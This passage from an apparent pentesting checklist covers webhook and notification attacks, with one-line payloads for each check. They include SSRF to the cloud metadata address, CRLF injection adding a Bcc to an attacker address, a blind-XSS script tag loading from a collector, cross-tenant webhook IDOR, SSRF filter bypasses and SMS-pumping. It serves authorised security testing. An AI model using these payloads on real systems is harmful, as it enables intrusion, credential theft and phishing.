<!-- status: done -->
## WEB-FXN-20 · Notifications / webhooks {#web-fxn-20}

> <span class="tag">`[AdvWebPentestChecklist]`</span> · **Teaches back to** [WEB-SRV-02](#web-srv-02) · **🔧 Payload bank** [→32](#web-hunt-32) · **Checks** 11 (3×P1, 5×P2)

> ⚠ **Lab / authorised use only — can modify data, run code, bypass auth, or disrupt service.** Benign proof only; never run in production.

**Feature focus.** Feature · outbound webhooks, email/SMS notifications, callbacks — comprehensive, step-by-step. Benign proof only. Tooling: Burp (Proxy/Repeater), your collector, a second tenant.

### Checks (priority order)

#### 🔴 **P1** SSRF via webhook / callback URL
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** you can set a webhook/callback URL the server calls.

1. Set the webhook to your collector and trigger it; confirm the server calls out (OOB).
2. Then point it at an internal host / cloud metadata and read what returns (prove reach only).

~~~~text
PAYLOAD: webhook_url=http://YOUR-COLLECTOR · http://169.254.169.254/latest/meta-data/
~~~~

**Confirm:** the server calls your URL / reaches internal.  
**Escalate:** SSRF → metadata. Prove reach, don't harvest.

#### 🔴 **P1** Webhook IDOR / cross-tenant delivery
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** webhook config carries an org/user id.

1. Create a webhook pointed at your endpoint but swap org to another tenant's id.
2. Read the delivered payloads for another tenant's event data.

~~~~text
PAYLOAD: POST /webhooks {"org":<OTHER>,"url":"//YOUR-COLLECTOR"}
~~~~

**Confirm:** you receive another tenant's events.  
**Escalate:** cross-tenant data exfil.

#### 🟠 **P2** Notification spoof / injection (email / SMS)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** you control a field placed into a notification.

1. Inject CRLF into a field that reaches the mail headers to add a recipient; inject HTML/links into the body.
2. Trigger the notification and confirm the spoofed/extra delivery.

~~~~text
PAYLOAD: name = Victim%0aBcc: attacker@x.com · HTML in a notified field
~~~~

**Confirm:** you inject headers/recipients/HTML into a notification.  
**Escalate:** phishing / spam / CRLF.

#### 🟠 **P2** Notification as an oracle / data leak
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** notifications echo app state.

1. Trigger a notification for another user's object (IDOR) and read the leaked data in the message.
2. Use delivery/non-delivery as a blind oracle for existence.

~~~~text
PAYLOAD: trigger notify on {B's object} → read B's data in the email
~~~~

**Confirm:** a notification leaks another user's data.  
**Escalate:** cross-user leak.

#### 🟠 **P2** Webhook signature / replay (inbound)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** inbound webhooks are "verified".

1. Check whether inbound webhooks verify a signature; replay a captured one.
2. Try forging an event with a leaked/guessed secret, or with the signature header dropped.

~~~~text
PAYLOAD: replay POST /webhook/in · drop the signature header
~~~~

**Confirm:** an unsigned/replayed webhook is accepted.  
**Escalate:** state forgery (e.g. mark an order paid).

#### 🟡 **P3** Notification flooding / cost abuse
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** triggering sends is unthrottled.

1. Loop a send-triggering action (invite, resend, notify) and watch for a rate limit.
2. Keep volume small; note SMS-pumping cost potential.

~~~~text
PAYLOAD: loop POST /resend / /invite
~~~~

**Confirm:** unthrottled outbound send.  
**Escalate:** spam / SMS-pumping cost.

#### 🟡 **P3** Stored XSS via webhook / notification name
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** config names render in a dashboard.

1. Plant a blind-XSS marker in the webhook/endpoint name.
2. Use a self-hosted collector; wait for an admin view.

~~~~text
PAYLOAD: webhook name = '"><script src=//YOUR-COLLECTOR/x.js></script>
~~~~

**Confirm:** the collector fires in the admin dashboard.  
**Escalate:** admin XSS.

#### Named exploit chains (disclosed reports)
<span class="tag">`[AdvWebPentestChecklist]`</span>

1. Real chains from disclosed HackerOne reports. Observe/recon freely; green-light before any state-changing exploit step, prove benignly, then stop.

#### 🔴 **P1** SSRF via webhook URL → cloud metadata · H1 #243277 (Mixmax) · #2301565 (HackerOne, $2,500)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** a webhook/notification setting lets you set a URL the server calls.

1. Set the webhook to http://169.254.169.254/latest/meta-data/ (or your collector), then trigger it.
2. Read the response/callback on your side.

**Confirm:** the server fetches internal metadata or pings you.  
**Impact:** SSRF → cloud credentials / internal enumeration.

#### 🟠 **P2** Allow-list / parser bypass on the webhook URL (DNS rebinding, CRLF)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** an SSRF filter blocks obvious internal hosts.

1. Try [::1], 127.0.0.1.nip.io, decimal/octal IPs, a redirect to internal, or DNS rebinding.

**Confirm:** the server reaches an internal target despite the filter.  
**Impact:** SSRF filter bypass.

#### 🟠 **P2** Access control: low-permission staff edit/delete webhooks & notifications · H1 #431633 & #1102660 (Shopify)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** webhook/notification management isn't bound to the right permission.

1. As a Settings-only (not Orders) staff user, create/edit/delete order webhooks via API/GraphQL.

**Confirm:** a wrongly-scoped role changes notification routing.  
**Impact:** intercept/suppress notifications; data redirection.
